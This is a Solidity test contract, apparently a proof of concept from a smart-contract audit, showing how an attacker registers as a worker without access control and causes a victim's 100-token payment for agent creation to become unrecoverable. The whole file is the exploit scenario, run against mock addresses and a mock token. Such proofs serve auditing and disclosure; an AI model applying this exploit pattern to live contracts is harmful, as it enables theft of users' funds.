// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_467_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        address attacker = address(0xBAD);
        address victim = address(0xCAFE);

        _setupPayment();

        _victim(victim);
        _attacker(attacker);
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_mistake", 1);

        // Attacker self-registers as a worker (no access control)
        vm.prank(attacker);
        blueprint.setWorkerPublicKey(hex"deadbeef");

        // Victim discovers attacker via getWorkerAddresses
        address[] memory workers = blueprint.getWorkerAddresses();
        require(workers.length > 0 && workers[workers.length - 1] == attacker, "attacker not registered");

        // Victim funds and approves the protocol for agent creation
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        // Victim creates agent paying 100e18 tokens, selecting attacker as private worker
        vm.prank(victim);
        blueprint.createAgentWithToken(
            projectId, "base64Proposal", attacker, "serverURL", address(mockToken)
        );

        // Attacker never deploys; victim's payment is unrecoverable
        assertEq(mockToken.balanceOf(victim), 900e18, "victim should have lost 100 tokens");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }
}
